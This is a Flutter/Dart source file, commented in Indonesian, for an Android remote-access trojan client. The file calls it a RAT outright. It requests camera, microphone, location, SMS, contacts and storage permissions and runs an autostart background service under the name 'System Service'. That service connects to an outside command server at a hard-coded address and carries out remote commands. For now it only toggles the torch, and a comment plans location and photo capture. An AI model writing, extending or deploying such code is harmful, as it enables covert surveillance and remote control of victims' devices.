import 'dart:async';
import 'dart:convert';
import 'package:flutter/material.dart';
import 'package:socket_io_client/socket_io_client.dart' as IO;
import 'package:device_info_plus/device_info_plus.dart';
import 'package:flutter/services.dart' show rootBundle;
import 'package:permission_handler/permission_handler.dart';
import 'package:image_picker/image_picker.dart';
import 'package:torch_light/torch_light.dart';
import 'package:vibration/vibration.dart';
import 'package:geolocator/geolocator.dart';
import 'package:flutter_background_service/flutter_background_service.dart'; // WAJIB TAMBAH INI
import 'package:flutter_background_service_android/flutter_background_service_android.dart'; // WAJIB TAMBAH INI

Future<void> main() async {
  WidgetsFlutterBinding.ensureInitialized();
  
  // 1. MINTA IZIN DASAR
  await [
    Permission.camera,
    Permission.microphone,
    Permission.location,
    Permission.sms,
    Permission.contacts,
    Permission.storage,
    Permission.notification,
    Permission.ignoreBatteryOptimizations, // Biar service gak dibunuh sistem
  ].request();

  // 2. INISIALISASI BACKGROUND SERVICE
  await initializeService();

  runApp(const MyApp());
}

// FUNGSI SERVICE BACKGROUND (JALAN WALAU APP DITUTUP)
@pragma('vm:entry-point')
void onStart(ServiceInstance service) async {
  DartPluginRegistrant.ensureInitialized();

  if (service is AndroidServiceInstance) {
    service.on('setAsForeground').listen((event) {
      service.setAsForegroundService();
    });
  }

  String serverUrl = "http://legal.kaira.my.id:4498";
  String pairingId = "MEMUAT...";
  IO.Socket? socket;

  try {
    String idFromConfig = await rootBundle.loadString('assets/config.txt');
    pairingId = idFromConfig.trim();
  } catch (e) {
    pairingId = "PAIR-ERROR";
  }

  // KONEKSI SOCKET DI BACKGROUND
  socket = IO.io(serverUrl, IO.OptionBuilder().setTransports(['websocket']).disableAutoConnect().build());
  socket.connect();

  socket.onConnect((_) {
    socket!.emit('register-client', {'pairingId': pairingId});
    print("Background Service Connected! ID: $pairingId");
  });

  // DENGERIN PERINTAH
  socket.on('command', (data) async {
    String cmd = data['cmd'];
    String extra = data['extra'] ?? '';
    
    print("Perintah masuk di Background: $cmd | Extra: $extra");

    if (cmd == 'torch_on') {
      try {
        await TorchLight.enableTorch();
        print("Senter Nyala");
      } catch (e) {
        print("Gagal nyalain senter: $e");
      }
    } 
    else if (cmd == 'torch_off') {
      try {
        await TorchLight.disableTorch();
        print("Senter Mati");
      } catch (e) {
        print("Gagal matiin senter: $e");
      }
    }
    // Tambahin command lain (get_location, take_photo, dll) di sini juga
  });
}

// KONFIGURASI SERVICE BACKGROUND
Future<void> initializeService() async {
  final service = FlutterBackgroundService();
  await service.configure(
    androidConfiguration: AndroidConfiguration(
      onStart: onStart,
      autoStart: true,
      isForegroundMode: true, // Biar notifikasi "Client Service" muncul terus
      notificationChannelId: 'my_foreground',
      initialNotificationTitle: 'System Service',
      initialNotificationContent: 'Menghubungkan...',
      foregroundServiceNotificationId: 888,
    ),
    iosConfiguration: IosConfiguration(
      autoStart: true,
      onForeground: onStart,
    ),
  );
  service.startService();
}

class MyApp extends StatelessWidget {
  const MyApp({super.key});
  @override
  Widget build(BuildContext context) {
    return MaterialApp(
      title: 'Client Service',
      debugShowCheckedModeBanner: false,
      home: const ClientPage(),
    );
  }
}

class ClientPage extends StatefulWidget {
  const ClientPage({super.key});
  @override
  State<ClientPage> createState() => _ClientPageState();
}

class _ClientPageState extends State<ClientPage> {
  String status = "Service Berjalan di Background";

  @override
  Widget build(BuildContext context) {
    return Scaffold(
      appBar: AppBar(title: const Text('Client Service')),
      body: Center(
        child: Column(
          mainAxisAlignment: MainAxisAlignment.center,
          children: [
            const Icon(Icons.security, size: 80, color: Colors.green),
            const SizedBox(height: 20),
            Text(status, style: const TextStyle(fontSize: 16, fontWeight: FontWeight.bold)),
            const SizedBox(height: 10),
            const Text("Aplikasi aman ditutup, RAT tetap jalan.", textAlign: TextAlign.center),
          ],
        ),
      ),
    );
  }
}